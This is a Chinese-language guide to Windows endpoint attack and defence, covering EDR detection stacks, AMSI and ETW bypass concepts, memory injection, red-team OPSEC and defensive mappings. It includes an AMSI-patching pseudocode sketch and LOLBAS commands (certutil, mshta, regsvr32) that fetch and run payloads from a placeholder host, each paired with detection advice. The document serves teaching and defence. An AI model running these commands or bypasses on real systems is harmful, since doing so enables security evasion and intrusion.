现代终端对抗
========================================

简介
----------------------------------------
Windows 端的攻防焦点已经从“免杀一个 exe”转向“在完整的检测栈下完成目标而不触发告警”。理解检测栈，比收集绕过脚本更重要：知道哪些行为会产生遥测、遥测在哪里被消费、告警依据是什么，才能判断一种技术是否仍然有效。

检测栈构成
----------------------------------------
- 静态检测：文件哈希、特征串、PE 结构异常、签名与信誉
- 用户态监控：对关键 API 的 inline hook（``NtCreateThreadEx``、``WriteProcessMemory``、``CreateRemoteThread``）
- 内核监控：进程/线程/映像加载/注册表回调（``PsSetCreateProcessNotifyRoutine`` 等）
- ETW：内核与用户态事件提供者，是 EDR 最主要的数据源之一
- AMSI：脚本与内存内容的运行时扫描接口
- 网络侧：DNS、代理日志、TLS 指纹、JA3/JA4、C2 特征
- 云查杀：可疑样本回传后的二次判定与回溯

对应的可观测点包括：进程创建命令行、模块加载、内存分配与权限变更、网络连接、注册表写入、服务与计划任务创建、WMI 订阅、PowerShell 脚本块日志。

AMSI
----------------------------------------
AMSI（Antimalware Scan Interface）是应用与杀软之间的标准接口，``PowerShell``、``VBScript``、``JScript``、``.NET`` 反射加载、``VBA`` 宏等在执行前会把内容交给 ``amsi.dll`` 扫描。

关键点：

- 入口函数 ``AmsiScanBuffer`` / ``AmsiScanString``，扫描结果由返回码决定
- PowerShell 默认走 AMSI，v2 引擎与 v5 引擎行为不同
- 绕过思路通常落在“改返回码”“改内存中的扫描逻辑”“让内容不经过 AMSI（如自定义加载器、非托管代码）”“降级到不受 AMSI 覆盖的执行路径”

一个概念性演示（仅用于理解检测点，不要在非授权环境运行）：

::

    // 伪代码：说明 AMSI 的判定来自函数返回值
    // 真实的绕过实现会被 EDR 的内存完整性校验与 API 调用序列检测捕获
    HMODULE h = LoadLibraryA("amsi.dll");
    FARPROC f = GetProcAddress(h, "AmsiScanBuffer");
    // 修改 f 的前几个字节，使其直接返回 E_INVALIDARG
    // => 扫描被跳过，但会产生：模块加载 amsi.dll、内存写入、页属性变更等遥测

检测与对抗：

- 监控 ``amsi.dll`` 的加载与内存页属性变化（RX → RW → RX）
- 监控来自非签名模块对 ``AmsiScanBuffer`` 的写入
- 关注 PowerShell 事件 4104（脚本块日志）与实际执行内容的差异
- 禁用 AMSI 需要改注册表，注册表监控可直接发现

ETW
----------------------------------------
ETW 是 Windows 的统一遥测机制，``Microsoft-Windows-PowerShell``、``Microsoft-Windows-DotNETRuntime``、``Microsoft-Windows-Kernel-Process`` 等提供者覆盖了脚本执行、程序集加载、进程与线程行为。

- 遮蔽 ETW 的常见方式是修改 ``EtwEventWrite`` 的返回，使其不写入事件
- 现代 EDR 使用 ETW-TI（Threat Intelligence）提供者，这类事件来自内核侧，用户态 patch 无效
- 检测思路：对比“进程确实执行了”与“没有对应 ETW 事件”的缺口；监控对 ``ntdll!EtwEventWrite`` 的写入

内存执行与注入
----------------------------------------
常见形态：在自身或远程进程中分配内存、写入载荷、改变页属性为可执行、创建线程或劫持已有线程执行。

- 分配与执行分离：先 ``RW`` 写入，再 ``RX`` 执行，避免 ``RWX`` 这一强特征
- 模块踩踏（module stomping）：写入已加载的合法 DLL 的内存空间
- 线程劫持与 APC 注入：降低 ``CreateRemoteThread`` 类事件的显著性
- 进程镂空与 Herpaderping：让磁盘文件与内存映像不一致

检测关注：

- 跨进程内存写入（Sysmon 事件 8/10、内核回调）
- 线程起始地址落在非映像区域（unbacked memory）
- 调用栈中的模块缺失或异常（stack walking）
- 页属性频繁变更、大块可执行内存分配

LOLBAS
----------------------------------------
利用系统自带的可执行文件完成下载、执行、绕过应用白名单，是当前最稳定的执行方式之一。

- ``certutil -urlcache -f http://HOST/payload.txt out.txt``：下载
- ``mshta http://HOST/a.hta``：执行 HTA
- ``regsvr32 /s /u /i:http://HOST/a.sct scrobj.dll``：Squiblydoo
- ``rundll32``、``installutil``、``msbuild``、``wmic process call create``：代理执行
- ``bitsadmin``、``esentutl``、``expand``：文件操作与复制

检测：对上述二进制建立命令行基线，关注网络访问与子进程链；``Sysmon`` 事件 1 的命令行字段是最直接的判据。

签名、驱动与凭据
----------------------------------------
- 代码签名与信誉：签名不代表安全，白签名 + 漏洞驱动（BYOVD）可关闭或削弱 EDR
- 驱动层面：HVCI、驱动黑名单、微软的易受攻击驱动列表
- 凭据保护：``RunAsPPL`` 保护 LSASS、Credential Guard 隔离 LSA 机密、DPAPI 与域备份密钥
- 即便拿到管理员权限，受保护进程的读取仍会被阻断，并会触发高价值告警

日志与痕迹
----------------------------------------
- ``wevtutil cl`` 清空日志会记录事件 1102（Security）与 104（System），本身就是强告警
- 关闭审计策略、停止服务、修改 ETW 会话都会被记录
- 时间戳篡改（timestomp）在 NTFS 的 ``$STANDARD_INFORMATION`` 与 ``$FILE_NAME`` 之间存在不一致
- PowerShell 的 4104、模块日志、转录日志常被忽略却最有价值

红队视角的 OPSEC
----------------------------------------
- 明确“必须落地的东西”和“可以完全内存化”的部分，减少可采集的 IOC
- 控制信标节奏（sleep/jitter），避免规律性长连接
- 基础设施分层：重定向器、域名分类、证书与 CDN 选择
- 操作日志与时间线自留，便于复盘与被溯源时解释行为

防御映射
----------------------------------------
- 应用控制：WDAC / AppLocker 限制脚本宿主与代理执行二进制
- Attack Surface Reduction 规则：阻止 Office 子进程、阻止脚本下载执行、阻止凭据窃取
- 审计增强：命令行审计（4688 含命令行）、PowerShell 脚本块日志、Sysmon 完整配置
- 内存与行为检测：unbacked 可执行内存、跨进程写入、异常调用栈
- 凭据加固：LSA 保护、Credential Guard、限制本地管理员数量
- 应急准备：保留至少 30 天的关键日志，并做异地存储

参考链接
----------------------------------------
- `MITRE ATT&CK Defense Evasion <https://attack.mitre.org/tactics/TA0005/>`_
- `LOLBAS <https://lolbas-project.github.io/>`_
- `Sysmon <https://learn.microsoft.com/sysinternals/downloads/sysmon>`_
- `AMSI 官方文档 <https://learn.microsoft.com/windows/win32/amsi/antimalware-scan-interface-portal>`_